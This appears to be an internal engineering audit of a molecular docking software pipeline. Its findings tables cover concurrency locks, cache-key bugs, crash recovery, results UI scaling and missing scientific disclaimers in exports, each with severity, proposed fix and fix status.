| P3-001 `[FIXED v2026-07-07 — re-verified Batch 20]` | **Critical** | Both | Run lock / concurrency | **Confirmed bug.** `run_pipeline()` never imports or calls anything from `run_lock.py` — no `acquire_lock`/`read_lock` check exists anywhere in the orchestrator. The lock is written only by the UI around `subprocess.Popen` (outside tagged scope) and is a plain unconditional JSON write with no "already held" check (`run_lock.py:43-51`). Any direct call to `run_pipeline()` (API job, batch queue, a second UI tab racing the subprocess spawn) can run concurrently against the same station and interleave writes to `pdbqt_ligands/`, `results/*.csv`, `pdbqt_receptors/`. | Have `run_pipeline()` itself acquire an exclusive lock (`O_EXCL`/`fcntl.flock`) at entry and raise/refuse if already held, instead of relying on an external, best-effort UI convention. | `run_lock.py:43-51`; `orchestrator.py:1-84` (no `run_lock` import), `200-310` | Yes — two sequential in-process `run_pipeline()` calls against one station must not both proceed |
| P3-002 [ALREADY OK — verified 2026-07-07] | **Critical** | Both | Orchestrator / bug | **Confirmed bug.** `pre_dock_skips` is only bound inside `if not skip_pre_dock_filter:` (`orchestrator.py:267-274`) but is referenced unconditionally at `orchestrator.py:669` in the `generate_summary_report(...)` call. Any caller passing `skip_pre_dock_filter=True` (a documented, first-class parameter of `run_pipeline`/`PipelineRunOptions.skip_pre_dock_filter` in `run_defaults.py:68`) hits `UnboundLocalError` on every successful run, right after docking finishes and results exist. | Initialize `pre_dock_skips: list[str] = []` before line 267, unconditionally. | `orchestrator.py:200-210,267-274,669` | Yes — `run_pipeline(..., skip_pre_dock_filter=True)` on a config that reaches the summary-report step |
| P3-003 `[FIXED v2026-07-07 — re-verified Batch 20]` | **High** | Both | Crash manifest / reliability | **Confirmed gap.** `begin_run_tracking()` writes `status: "in_progress"` (`run_manager.py:123-134`). Recovery relies entirely on the `except BaseException`/`finally` blocks in `run_pipeline` (`orchestrator.py:739-777`) — both are ordinary Python cleanup code that **does not run on `kill -9`, OOM-killer SIGKILL, or host power loss**. `test_orchestrator_crash_manifest.py` only exercises an in-process `RuntimeError` (`test_orchestrator_crash_manifest.py:41-53`), which does hit the `except` path — it never simulates the no-cleanup-runs case. `list_run_history()` flags `orphaned: true` for any `in_progress` manifest (`run_manager.py:258-259`) but nothing anywhere in tagged files repairs it. | Add a startup/periodic sweeper that cross-checks `in_progress` manifests against `run_lock`'s dead PID and rewrites them `failed`, since in-process exception handling can never cover SIGKILL. | `run_manager.py:123-134,258-259`; `orchestrator.py:739-777`; `test_orchestrator_crash_manifest.py` | Yes — a manifest left `in_progress` with no matching live PID should be classified/repaired, not just flagged |
| P3-004 `[FIXED v2026-07-07]` | **High** | Customer | Pharmacophore filter | **Confirmed bug, proven by the project's own test.** `row_passes_hbond_filter`/`_token_match_keys` never match a `chain:resnum` token (e.g. `A:217`) against PLIP's `ASP217(2.8A)`-style cells — `test_pharmacophore_filter.py:16` explicitly asserts `row_passes_hbond_filter(row, ["A:217"]) is False`. The UI text input's own help text advertises **both** formats as valid (`"e.g. ASP217, A:217"`, `ui/app.py:1372`). Enforcement (`filter_screening_by_required_hbonds`) only runs **after** full docking + PLIP (`orchestrator.py:599-614`), so a user who types `A:217` pays for a complete docking run and then silently loses every ligand with no error, only a per-ligand warning log line. | Normalize `A:217`-style tokens to residue name + number using the receptor structure (or reject them at dry-run time) so `_token_match_keys` can actually match PLIP output. | `pharmacophore_filter.py:24-44`; `ui/app.py:1369-1372`; `orchestrator.py:599-614`; `test_pharmacophore_filter.py:15-17` | Yes — end-to-end `run_pipeline` with `required_hbond_residues: ["A:217"]` against a PLIP row containing `ASP217`, asserting it is *not* silently dropped |
| P3-005 [FIXED v2026-07-07 — Tier 2 B2] | **High** | Customer | Cache key / correctness | **Confirmed bug — this is the cache-collision case you asked about.** Ligand SDF/PDBQT cache invalidation is keyed on `(name, SMILES)` only (`orchestrator.py:371-377`), compared against `cached_smiles`, which is populated **from the ADMET profile CSV and only when `Feature.ADMET_DASHBOARD` is enabled** (`orchestrator.py:352-364`, a Pro-tier feature per `tier_manager.py:23,41`). The cache key never includes `docking_params.num_conformers`, `random_seed`, `allow_desalt`, or protonation/tautomer settings. Two runs with identical SMILES but different `num_conformers`/`random_seed` will silently reuse stale conformers/PDBQT — a genuine "different runs, same key, wrong result" collision. | Fold `num_conformers`, `random_seed`, and desalt/protonation toggles into the per-ligand cache key (e.g. a small hash written alongside the SDF), not just SMILES identity. | `orchestrator.py:352-399` | Yes — same ligand SMILES, different `random_seed`/`num_conformers` between two runs must not reuse the first run's SDF/PDBQT |
| P3-006 `[FIXED v2026-07-07 — re-verified Batch 20]` | **High** | Customer | Cache invalidation / performance | **Confirmed bug — the flip side of P3-005.** On **Academic tier** (the default, `Feature.ADMET_DASHBOARD` disabled), `cached_smiles` stays `{}` for the entire run (`orchestrator.py:356-364` — the `if admet_enabled:` branch that populates it from disk never executes). The check `if cached_smiles.get(name) == smi: continue` (`orchestrator.py:372`) is therefore **always false**, so every ligand's SDF/PDBQT is unconditionally deleted and regenerated (`orchestrator.py:373-377`) on **every single run**, even reruns of an unchanged config. Ligand-prep caching effectively does not exist for non-Pro customers — full 3D conformer generation + OpenBabel/Meeko conversion cost is paid every run. | Decouple ligand-cache identity tracking from the Pro-only ADMET CSV; maintain a small always-on `{name: smiles}` sidecar file (or hash) regardless of tier. | `orchestrator.py:352-377` | Yes — Academic-tier run twice with an unchanged config must reuse existing `pdbqt_ligands/*.pdbqt` (currently fails) |
| P3-007 `[FIXED v2026-07-07 — re-verified Batch 20]` | **High** | Vendor | Run lock / reliability | **Risk, plausible on this deployment model.** `is_process_alive()` (`run_lock.py:20-27`) is a bare `os.kill(pid, 0)`. The lock file lives under the station's persistent `runs/` volume (`paths.py` — mounted across container restarts per project conventions), but PIDs reset to low numbers (1, 2, 3…) on every container restart. A stale lock recorded before a restart can therefore match an unrelated, currently-running process after restart, causing `clear_stale_lock()`/`sync_session_pipeline_from_lock()` (`run_lock.py:100-125`) to wrongly conclude the old run is still alive — the UI could then send `SIGTERM`/`SIGKILL` (`PipelineHandle.terminate`/`kill`, `run_lock.py:77-87`) to an unrelated process, or show "pipeline running" forever with no way to clear it. | Store a run-start monotonic/boot-id or high-entropy token alongside the PID in the lock payload, and only trust a lock whose boot-id matches the current container boot. | `run_lock.py:20-27,68-97,100-125` | Yes — simulate lock written by "old" PID that coincidentally matches a live PID after a fresh `is_process_alive` check |
| P3-008 [FIXED v2026-07-07 — Tier 2 B11] | **Medium-High** | Customer | Dry-run / reliability | **Confirmed bug.** For ensemble targets with configured `ensemble_members`, `validate_pipeline_config` calls `_validate_flex_residues(raw_pdb, target_info.get("flexible_residues", []))` unconditionally at `dry_run.py:178`, **before** checking `raw_pdb.exists()` at line 179. For ensemble configs, `raw_pdb` is the *non-ensemble* default path (`dry_run.py:156`) which is typically never downloaded. If `flexible_residues` is also configured, `_validate_flex_residues` calls `PDBParser().get_structure(...)` on a nonexistent file (`dry_run.py:51-52`), raising an uncaught `FileNotFoundError` that crashes dry-run instead of returning a validation error. Not covered by `test_dry_run_ensemble.py` because its fixture config never sets `flexible_residues`. | Guard the call with `if raw_pdb.exists()` before invoking `_validate_flex_residues`, and/or run flex-residue validation per ensemble member (it's currently skipped entirely for ensemble members — only grid-box is re-validated per member at `dry_run.py:257-292`). | `dry_run.py:150-181,257-292`; `tests/test_dry_run_ensemble.py` | Yes — ensemble config with `flexible_residues` set and no default raw PDB present must return a `DryRunResult` with errors, not raise |
| P3-009 `[FIXED v2026-07-07 — re-verified Batch 20]` | **Medium** | Vendor | Run manager / concurrency | `create_run_folder` derives `run_id` from `datetime.now(...).strftime("run_%Y%m%d_%H%M%S")` — **1-second resolution** — and creates the directory with `mkdir(parents=True, exist_ok=True)` (`run_manager.py:38-46`). Two runs started within the same wall-clock second (plausible given P3-001's lack of enforced mutual exclusion) collide on the exact same `run_dir`, silently overwriting each other's `config_snapshot.yaml` and `manifest.json`. | Add a random suffix or microsecond precision to `run_id`, and/or fail instead of silently reusing an existing directory. | `run_manager.py:38-46` | Yes — two `create_run_folder` calls within the same second must not collide |
| P3-010 `[FIXED v2026-07-07 — re-verified Batch 20]` | **Medium** | Vendor | Receptor cache | Same bug class as the already-known `docking_engine._flex_cache_key` issue, but in a **different tagged function**: `_prepare_receptor_conformer`'s cache-validity check uses `mt={int(source_pdb.stat().st_mtime)}` — second-resolution (`orchestrator.py:129`). A receptor PDB regenerated within the same second (e.g. rapid `force_reprotonation` retry, or re-uploading a custom PDB) reuses the stale `.pdbqt`/protonated PDB silently. | Hash file bytes (or at least use nanosecond mtime) instead of truncated integer seconds. | `orchestrator.py:107-131` | Yes — regenerate `source_pdb` content within the same second and assert the cache is invalidated |
| P3-011 [FIXED v2026-07-07 — Tier 2 B2] | **Medium** | Customer | Cache key / results policy | The default `results_policy` is `"additive"` (`results_policy.py:19`), which means changing `docking_params` (box, exhaustiveness, scoring engine) between runs on the same ligand/target **appends** a new screening row rather than invalidating the old one (merge behavior lives in `docking_engine.py`, out of this phase's file set, but the policy that permits it is tagged). `apply_results_policy_before_run`'s `replace_run`/`fresh` clearing (`results_policy.py:53-97`) is keyed purely on ligand/target **name**, with no awareness of which docking parameters produced the row being cleared. Under the default policy, two differently-configured runs on the same ligand/target can leave both an old and a new score in the same CSV with no way to tell them apart downstream. | Document/attach the docking-param hash to each result row so stale rows are at least identifiable, and consider warning when `additive` policy is combined with a changed `docking_params` block versus the prior run's manifest. | `results_policy.py:22-50,113-117` | Yes — additive rerun with changed `exhaustiveness` should not produce indistinguishable duplicate rows |
| P3-012 | **Medium** | Vendor | Pre-dock filter / performance | Pre-dock PAINS/SA filtering runs **after** protonation expansion (up to `max_protonation_states`, default 2×) and tautomer expansion (up to `max_tautomers`, default 3×) — `orchestrator.py:252-274`. Each enumerated variant of the same parent scaffold is redundantly PAINS/SA-scored. Not a correctness bug (nothing wrongly escapes the filter) and it still correctly precedes the expensive 3D-conformer/docking phase (`orchestrator.py:335+`), but it wastes RDKit work proportional to the enumeration multiplier. | Filter on base SMILES before protonation/tautomer expansion, or de-duplicate by parent ID before re-filtering variants. | `orchestrator.py:248-274` | Optional — assert filter call count doesn't scale with tautomer/protonation multiplier |
| P3-013 [FIXED v2026-07-07 — Tier 2 B11] | **Medium** | Customer | Duplicate ligands | `find_duplicate_smiles()` (`duplicate_ligands.py:10-35`) is invoked only from the UI as an informational warning (per grep, its only non-test caller is `ui/app.py`); `orchestrator.py` has no import of it and docks every active ligand name independently (`orchestrator.py:435-559` loops `flat_ligands` by name, not canonical SMILES). Two differently-named ligands with identical canonical SMILES double-spend CPU/GPU with no dedup or gate at the orchestration layer. | Optionally dedupe (or at minimum copy scores) across ligand names sharing canonical SMILES before/after `virtual_screening()`. | `duplicate_ligands.py:10-35`; `orchestrator.py:339-411,504-559` | Yes — two ligand names with identical canonical SMILES should not incur two independent dock calls |
| P3-014 `[FIXED v2026-07-09 — Batch 25.1]` | **Medium** | Customer | Complexity estimate | `estimate_run_complexity()` computes `active_ligands × tautomer_multiplier × receptor_conformations` only (`complexity_estimate.py:59-61`) — it ignores `physiological_protonation` multiplier, `num_conformers`, `exhaustiveness`, PLIP, GNINA CNN rescoring, covalent prep, and flexible-residue prep cost. It is used exclusively for UI display/threshold warnings (`ui/components/complexity_panel.py`, `ui/app.py`) — confirmed **not** wired into `orchestrator.py` or `dry_run.py`, so it is not safety-critical, but its numbers can meaningfully understate real wall-clock time (e.g. a protonation-heavy or high-exhaustiveness run). | Label the UI panel explicitly as "task-count proxy, not wall-clock estimate," or extend the formula to include protonation multiplier and exhaustiveness as a rough weight. | `complexity_estimate.py:44-70` | Optional — document/assert current formula excludes protonation multiplier |
| P3-015 `[WONTFIX — documented cooperative cancel; UI uses SIGTERM]` | **Medium** | Vendor | Cancel / reliability | **Confirmed dead-code-by-design for the primary (UI) flow.** `cancel.py`'s `_cancel_event`/`_active_proc` (`cancel.py:12-14`) are plain module globals. When `run_pipeline` executes in a UI-spawned `subprocess.Popen` (the documented flow), that subprocess is a **separate OS process** with its own fresh Python interpreter and module state — `request_cancel()` called in the parent Streamlit process can never make `is_cancelled()`/`check_cancelled()` return `True` inside that child subprocess, because there is no shared memory across the process boundary. `orchestrator.py` itself never calls `check_cancelled()` at all (confirmed by grep — only `docking_engine.py` does), so this cooperative mechanism only has any effect at all when `run_pipeline` executes in-process (e.g. an API worker thread), never for the UI subprocess path, which relies entirely on OS-level `SIGTERM`/`SIGKILL` of the whole process. | Document this constraint explicitly, or replace the in-memory `_cancel_event` with the same filesystem-backed mechanism as `run_lock.py` so cancellation actually crosses the process boundary for the UI flow. | `cancel.py:1-61`; `orchestrator.py` (no `check_cancelled` call) | Yes — assert that `request_cancel()` in one process has no effect on `is_cancelled()` in a separate process (documents the current limitation) |
| P3-016 [FIXED v2026-07-07 — Tier 2 B1] | **Low-Medium** | Vendor | Run manager | `upsert_run_record()` is only called on the successful-completion path inside the `try` block (`orchestrator.py:725-734`), never in the `except BaseException`/`finally` crash-handling paths. Combined with P3-003, a run that crashes mid-pipeline never appears in the workspace DB at all (for Enterprise/`AUDIT_TRAIL` tier), even though its manifest exists on disk as `in_progress`/`failed`. | Call `upsert_run_record` at `begin_run_tracking` time too (status `in_progress`), and again in the crash-handling paths with the terminal status. | `orchestrator.py:309-311,725-734,739-777` | Yes — crashed run should still produce a DB row with `status=failed` |
| P3-017 `[FIXED v2026-07-09 — Batch 26]` | **Low** | Vendor | Run manager / UX | `list_run_history()` marks **every** `status == "in_progress"` manifest as `orphaned: true` (`run_manager.py:258-259`), including a run that is genuinely, currently executing (not crashed) — there is no cross-check against `run_lock`'s live PID or `_latest_run_id`. This is a false-positive labeling issue, not a crash-recovery failure. | Only flag `orphaned` when the manifest's PID/run_id doesn't match a currently-held, live `run_lock`. | `run_manager.py:240-263`; `run_lock.py:16-40` | Optional — active run should not show `orphaned: true` in history while genuinely running |
| P3-018 | **Medium** | Vendor | Test coverage | Cross-referencing modules against their tagged tests: `run_lock.py` has only single-process acquire/release/stale-clear tests (`test_run_lock.py`, 2 tests total) — no concurrent-acquire, no `sync_session_pipeline_from_lock` coverage at all. `cache_manager.py` tests cover SDF delete + archive only (`test_cache_manager.py`, 3 tests) — `remove_csv_row` action, docked-pose glob deletion, and `find_archivable_results` completeness are untested. `pre_dock_filter.py` has exactly one test (warfarin PAINS bypass) — no SA-over-threshold rejection, invalid-SMILES, or `skip_pains=False` case. `run_defaults.py` and `cancel.py` have **zero** tagged test files exercising them at all (no `merge_run_defaults`, `pipeline_options_from_workflow`, or any `cancel.py` function appears in any tagged test). `dry_run.py`'s `validate_pipeline_config_file()` wrapper is never called by any tagged test. | Add targeted unit tests per module listed; prioritize `run_lock` concurrent-acquire (would immediately expose P3-001) and `pre_dock_filter` SA-rejection. | `tests/test_run_lock.py`, `tests/test_cache_manager.py`, `tests/test_pre_dock_filter.py`; no test file for `run_defaults.py`/`cancel.py` | (self) |
| P3-019 `[FIXED v2026-07-07 — re-verified Batch 20]` | **High (risk, unverified)** | Vendor | Cross-station isolation | **Risk, could not fully verify — depends on `paths.py`/`api/server.py`, not tagged this phase.** Every tagged module resolves paths via `rel()`, which reads a **plain module-level global** `_active_station` (`paths.py:10,33-50`), mirrored into `os.environ["DOCKING_PRO_STATION"]`. `run_lock.py`'s per-station isolation (`lock_path()` → `rel("runs", ...)`) is entirely dependent on this global being correct at call time. If the API server ever runs multiple station jobs concurrently in separate threads within one process (the project's own Phase-0 journey map states the API "runs the pipeline synchronously in a worker thread" per job), a second thread's `set_active_station()` call would silently redirect the first thread's in-flight `rel()` calls to the wrong station's directory — a severe cross-tenant data-corruption vector that would also make run-lock's per-station scoping meaningless. | Verify whether `api/server.py` ever runs two `run_pipeline()` calls concurrently in different threads within one process; if so, replace the global with `contextvars.ContextVar` or pass workspace root explicitly through the call chain instead of via global state. | `paths.py:10,33-71` (not tagged, but is a direct dependency of every tagged file's `rel()` calls) | Yes — two threads setting different active stations concurrently must not cross-contaminate `rel()` resolution (needs `api/server.py`, out of this phase's scope, to fully confirm reachability) |

## Phase 3 Top Must-Fix

1. **P3-002** — `pre_dock_skips` `UnboundLocalError` crashes every successful run invoked with `skip_pre_dock_filter=True` (the batch/API path's normal usage) right after docking completes.
2. **P3-001** — `run_pipeline()` never checks or acquires `run_lock` at all; the lock is a UI-only convention, so API/batch/direct callers have zero concurrency protection.
3. **P3-006** — Ligand SDF/PDBQT caching is silently disabled for all non-Pro (Academic tier, the default) customers — every run pays full conformer-generation + PDBQT-conversion cost regardless of whether inputs changed.
4. **P3-005** — Where the ligand cache *does* activate (Pro/ADMET tier), its key ignores `num_conformers`/`random_seed`, so changing those parameters silently reuses stale conformers under the same SMILES key.
5. **P3-004** — `A:217`-style pharmacophore residue tokens (a UI-documented, accepted input format) never match PLIP output, so post-dock H-bond enforcement silently drops every ligand only *after* the full docking+PLIP cost has already been paid.

## Open Questions

1. Does `api/server.py` (out of this phase's scope) ever execute two `run_pipeline()` calls concurrently within the same process on different threads? This determines whether P3-019's global `_active_station` state is a live cross-tenant corruption risk or a latent one — needs the API-server phase to confirm.
2. Is one-active-run-per-station a hard product requirement? If so, should the fix for P3-001 be enforced *inside* `run_pipeline()` itself (so API/batch/CLI all inherit it), rather than only at the UI subprocess-spawn call site?
3. For P3-006 (broken ligand caching on Academic tier): was tying cache-identity tracking to the Pro-only ADMET CSV intentional (i.e., "no caching guarantee below Pro tier" as a product decision), or purely an accidental side effect of reusing `admet_old`/`cached_smiles` for two unrelated purposes?
4. Should `results_policy` (P3-011) default to `replace_run` instead of `additive`, or otherwise attach a docking-param fingerprint to each result row, so customers can tell which rows came from which configuration?
5. Given P3-015 (cancel.py is structurally inert for the UI subprocess flow), is graceful mid-target cancellation ever actually needed for the UI, or is "kill the whole subprocess" considered acceptable product behavior? If the latter, `cancel.py`'s cooperative-cancel code path is dead weight worth documenting or removing.
6. Should container/host restarts invalidate all pre-existing `run_lock` files unconditionally (since PIDs are never trustworthy across a restart), rather than relying on `is_process_alive()`'s PID check (P3-007)?

Phase 6 audit of the tagged results/export UI components and tests. Findings below separate **confirmed bugs** (reproducible from code) from **risks/opinions**.

| ID | Severity | Audience | Area | Finding | Fix (1–2 sentences) | Files | Test to add? |
|---|---|---|---|---|---|---|---|
| P6-001 [FIXED v2026-07-07 — Tier 2 B6 / Batch 20] | High | Customer | PLIP / multi-target | **Confirmed bug:** `_plip_row_for_ligand` calls `match_plip_rows(scoped, ligand_id)` without `Receptor`/target (L52), then returns `match.iloc[-1]` (L55). Same `Ligand_ID` docked to multiple targets can show the wrong receptor’s contacts. `test_plip_ligand_id.py` expects receptor-aware matching; `test_plip_scope.py` only covers `_scoped_plip_df` run_id filtering, not this path. | Pass target from export row (`Target`/`Receptor`) into `match_plip_rows`, and split the ligand picker into ligand+target (or show receptor on each card). | `plip_panel.py` L43–55, L119–120; `test_plip_scope.py` L10–21; `test_plip_ligand_id.py` L12–22 | Yes — `_plip_row_for_ligand` with duplicate ligand across two receptors |
| P6-002 [FIXED v2026-07-07 — Tier 2 B6 / Batch 20] | High | Customer | Ligand detail | **Confirmed bug:** Ligand picker dedupes IDs (`unique()` L30) but row lookup uses `.iloc[0]` (L32) when multiple rows share a `Ligand_ID` (multi-target campaigns). Metrics/PLIP/SMILES can be from the wrong target. | Key selection on `(Ligand_ID, Target)` or filter `df` to the chosen target before `.iloc[0]`. | `ligand_detail.py` L30–32, L48 | Yes — multi-target same `Ligand_ID` selects correct row |
| P6-003 [FIXED v2026-07-07 — Tier 2 B6] | High | Both | Performance / scale | **Confirmed:** Main results table materializes styling for every row (`styled_df.style.apply(_style_row, axis=1)` L43) then renders the full styled frame via `st.dataframe(styled, …)` L53–54 — no pagination/chunking. Large batches hold the entire styled DataFrame in memory each rerun. | Paginate or cap rows with “show all”; avoid per-row `.style.apply` at scale (precompute a display subset or use column formatting only). | `results_table.py` L29–43, L53–54 | Yes — benchmark/render test with N≈5000 rows |
| P6-004 [FIXED v2026-07-07 — Tier 2 B6] | High | Both | Performance / scale | **Confirmed:** Structure viewer builds a selectbox over every pose file (`pose_dir.glob("*_docked.pdbqt")` L69, L74–87) and embeds the full receptor PDB in HTML (`read_text` → base64 L124–126). Large batch campaigns degrade UI load and browser memory. | Search/filter pose picker; lazy-load viewer; optionally omit receptor for very large libraries. | `structure_viewer.py` L69–87, L124–126, L109–110 | Yes — pose list capped/filtered when count > threshold |
| P6-005 [ALREADY OK — verified 2026-07-07 — Batch 17] | Medium | Customer | Bad science / methodology | **Risk:** `render_run_comparison_panel` compares manifest scores with no run metadata (engine, tier, GNINA vs Vina, box settings). Labels “older/newer” (L62–71) are cosmetic; defaults assume `list_run_history` order. Delta_kcal_mol can mix incompatible runs without disclosure. | Show run manifest fields (engine, tier, receptor set) and warn/block when engines or scoring modes differ. | `run_comparison.py` L15–35, L60–94 | Yes — incompatible-engine comparison shows warning |
| P6-006 [ALREADY OK — verified 2026-07-07 — Batch 17] | Medium | Customer | Bad science / methodology | **Risk:** `build_multi_target_long_table` merges all screening CSVs, scopes, then `drop_duplicates(["Ligand","Target"], keep="first")` (L47) — arbitrary row when duplicates exist (re-runs, mixed engines). Matrix presents all cells as comparable Vina ΔG (L68–82) with no provenance. | Disclose run_id/engine per cell or keep best/latest explicitly; warn when duplicate ligand×target rows disagree. | `matrix_results.py` L13–47, L59–82 | Yes — duplicate CSV rows resolve predictably with warning |
| P6-007 [FIXED v2026-07-07 — Tier 2 B6] | Medium | Customer | ADMET / heuristics | **Risk:** Pro ADMET dashboard renders `Pass`/`Flag` traffic labels (L13–15, L45–50) with no in-panel disclaimer that hERG/CYP/logS are heuristics, distinct from measured ADMET or Vina ΔG. Upgrade blurb mentions “heuristics” (L21) but live dashboard does not. | Add persistent caption/badge: “Rule-based estimates — not experimental ADMET”; visually separate from docking-score metrics. | `admet_dashboard.py` L30–51 | Yes — dashboard renders heuristic disclaimer text |
| P6-008 [ALREADY OK — verified 2026-07-07 — Batch 17] | Medium | Customer | Results scope | **Confirmed gap:** `render_inline_result_previews` globs affinity/heatmap PNGs from disk (L14–31, L34–64) with no `view_scope`/`selected_run_id`. “Latest run only” scope elsewhere can still show campaign-wide figures. | Pass scope into preview discovery or regenerate plots per scoped export dataframe. | `result_previews.py` L14–31, L34–64 | Yes — scoped “latest” excludes older run figures |
| P6-009 [FIXED v2026-07-07 — Tier 2 B11] | Medium | Both | Batch run / cancel | **Confirmed gap:** `batch_run.py` has no cancel/stop control and does not use cooperative cancellation; `run_batch_queue` runs synchronously inside the button handler (L168–212). Sidebar pipeline cancel (elsewhere) is not wired here. Mid-flight abort leaves checkpoint for resume (L121–125) but no in-panel “cancelled” state. | Add “Cancel batch” calling shared cancel + checkpoint update; disable Run while active and reflect partial/cancelled status. | `batch_run.py` L168–230; `progress_panel.py` L8–24 | Yes — cancel mid-batch updates checkpoint and UI state |
| P6-010 [FIXED v2026-07-07 — Tier 2 B11] | Medium | Both | Batch run / state | **Confirmed:** On batch exception, UI shows `st.error` (L229–230) but `clear_batch_checkpoint()` runs only on success (L228). Checkpoint UI (L121–125) reflects partial progress on reload — correct — but the failed run’s progress bar/table may be stale within the same session. | On failure, persist checkpoint explicitly and render “paused at X/Y — resume or clear” instead of a bare error. | `batch_run.py` L121–125, L228–230 | Yes — failed batch leaves recoverable checkpoint message |
| P6-011 [FIXED v2026-07-07 — Tier 2 B6] | Medium | Customer | Export / tier UX | **Finding (product):** `render_export_panel` has **no** `Feature`/tier gate — CSV, Excel, and PDF buttons render for all tiers (L36–79). Caption unconditionally claims export includes “Lipinski/QED ADMET flags” (L81–83). Tier stripping (if any) happens outside this file (Phase 7). | Either gate Pro-only formats in UI or rewrite caption to match Academic export contents. | `export_panel.py` L15–83 | Yes — Academic tier export panel caption matches columns |
| P6-012 [FIXED v2026-07-07 — Batch 17] | Low | Customer | Upgrade UX | **Risk:** `render_upgrade_panel` says “visit the licensing page” (L15) but provides no link/action. `run_comparison` Academic preview shows synthetic rows labeled “Preview” (L44–51) — low mislead risk. | Add a real upgrade URL or in-app licensing hook; keep preview data clearly synthetic (already partially done). | `upgrade_panel.py` L10–16; `run_comparison.py` L40–51 | Optional |
| P6-013 `[FIXED v2026-07-09 — Batch 26]` | Low | Customer | VS metrics | **OK with caveat:** `render_vs_metrics_panel` labels ROC-AUC/EF@1% separately (L15–16, L41–42) and requires uploaded `ligand_id/score/label` CSV (L31–34). Passed `scores_df` is ignored when no upload (L21–26) — missed QoL, not a science bug. | Pre-fill uploader template from scoped docking scores while still requiring user labels. | `vs_metrics_panel.py` L13–42 | Optional |
| P6-014 | Low | Vendor | Test coverage | **Confirmed gap:** Tagged tests cover scope policy, PLIP parsing/backfill, matrix pivot, and `_scoped_plip_df` — **no tests** for `results_table`, `export_panel`, `batch_run`, `run_comparison`, `ligand_detail`, `structure_viewer`, or `render_plip_panel` integration. | Add component-level tests for the highest-risk paths (P6-001–004, P6-009). | `tests/test_results_policy.py`, `tests/test_results_visualizations.py`, `tests/test_plip_*.py` | Yes — broad Phase 6 UI test module |
| P6-015 `[FIXED v2026-07-09 — Batch 26]` | Low | Vendor | Matrix / batch render | **Confirmed:** Post-batch UI renders full result frames: `status_table.dataframe(df)` (L216–227); cloud completion `st.dataframe(df)` (L35). Same all-in-memory pattern as results table. | Cap display rows with download-for-full-results pattern. | `batch_run.py` L35, L216–227 | Yes |

---

## Phase 6 Top Must-Fix

1. **P6-001** — PLIP panel receptor-agnostic matching (`match_plip_rows` without target + `iloc[-1]`).
2. **P6-002** — Ligand detail `.iloc[0]` wrong row for multi-target duplicate `Ligand_ID`.
3. **P6-003** — Full-campaign `style.apply` + `st.dataframe` on unbounded results table.
4. **P6-005 / P6-006** — Run comparison and matrix view compare scores across runs/engines without disclosure.
5. **P6-009** — Batch queue has no cancel path; UI cannot reflect aborted in-flight state.

---

## Open Questions

1. **Export policy intent:** Should Academic users get PDF/Excel with ADMET columns stripped downstream, or should `export_panel` gate formats explicitly? (Panel currently shows all three buttons — `export_panel.py` L36–79.)
2. **`list_run_history` ordering:** Are run IDs newest-first? Run comparison default indices (baseline `index=1`, compare `index=0`) depend on that (`run_comparison.py` L54–74) — not verifiable from tagged files alone.
3. **PLIP ligand dropdown semantics:** Should the card be per `(Ligand_ID, Target)` everywhere (panel, detail drawer, structure tab), or is duplicate `Ligand_ID` across targets disallowed by config?
4. **Batch cancel scope:** Should batch CSV queue reuse `pipeline.cancel.request_cancel()` from the main dock sidebar, or need its own checkpoint-aware cancel?
5. **`library_tables.py` in Phase 6:** Tagged but used in Setup, not results/export — confirm it was included intentionally or defer to Phase 5.

| ID | Severity | Audience | Area | Finding | Fix (1–2 sentences) | Files | Test to add? |
|----|----------|----------|------|---------|---------------------|-------|--------------|
| P7-001 [FIXED v2026-07-07 — Tier 2 B7 / Batch 20] | **High** | Customer | Bad science | **Confirmed:** `build_methods_paragraph()` reads live `config.yaml` (or caller dict), not the run `manifest.json`. Post-run config edits produce methods text that does not match what actually ran. | Load docking params, engine, seed, and receptor list from the selected/latest run manifest (same source as PDF seed logic); fall back to config only when no manifest exists. | `methods_export.py` L15–55 | Yes |
| P7-002 [FIXED v2026-07-07 — Tier 2 B7] | **High** | Customer | Bad science | **Confirmed:** Methods text silently substitutes hardcoded defaults when keys are missing (`exhaustiveness=16`, `num_modes=9`, `energy_range=3.0`, `min_rmsd=1.0`, `random_seed=42` at L29–33), which may differ from executed runs. | Require manifest values for exports tied to a run; omit or mark “unknown” rather than inventing defaults in publication text. | `methods_export.py` L29–33 | Yes |
| P7-003 [FIXED v2026-07-07 — Tier 2 B7] | **High** | Customer | Bad science | **Confirmed:** Methods paragraph asserts fixed procedures not verified from run data: “RDKit ETKDGv3” (L51), “grid boxes centered on co-crystal ligands unless manually overridden” (L52–53), “GNINA 1.x” (L40), generic Vina wording with no version (L44). | Generate those clauses only from manifest/config flags actually used (prep mode, box source, tool versions recorded at run time). | `methods_export.py` L38–54 | Yes |
| P7-004 [FIXED v2026-07-07 — Section A Batch 7 / Batch 20] | **Critical** | Customer | Bug | **Confirmed:** PDF ADMET section reads `hERG_risk`, `cyp_inhibition_risk`, `logS_estimate` (L165–166), but `build_export_dataframe()` exports `heuristic_hERG_risk`, `heuristic_cyp_inhibition_risk`, `heuristic_logS_estimate` (report_export L36–38, L205–209). PDF ADMET lines will show empty hERG/CYP/logS even when CSV has values. | Use the same column names as `EXPORT_COLUMNS`, or rename in one shared mapping used by PDF and tabular exports. | `pdf_export.py` L165–166; `report_export.py` L36–38 | Yes |
| P7-005 [FIXED v2026-07-07 — Section A Batch 7 / Batch 20] | **Critical** | Customer | Bad science | **Confirmed:** No export artifact embeds required disclaimers from `docs/SCIENTIFIC_LIMITATIONS.md` (non-calibrated scores L7–8; heuristic ADMET L20–21; predicted PLIP L25–26; rigid fallback L9; tier pose limits L26–27). Methods/PDF/CSV/figures present scores and ADMET as factual without limitation language. | Append a standard “Limitations” block (short bullet list from SCIENTIFIC_LIMITATIONS) to methods text, PDF footer, and a CSV README/metadata sheet. | All tagged export/viz modules; `SCIENTIFIC_LIMITATIONS.md` L5–49 | Yes |
| P7-006 [FIXED v2026-07-07 — Tier 2 B7] | **High** | Customer | Bad science | **Risk:** PDF table column “Band” uses `_score_band()` Strong/Medium/Weak (L24–31, L129–147) without “heuristic” labeling, while CSV uses `Heuristic_Binder_Band` (report_export L22, L72–78). Publication PDF implies validated affinity tiers. | Rename PDF column to “Heuristic band” and add one-line score disclaimer in the PDF summary section. | `pdf_export.py` L24–31, L129–147; `report_export.py` L22, L72–78 | Yes |
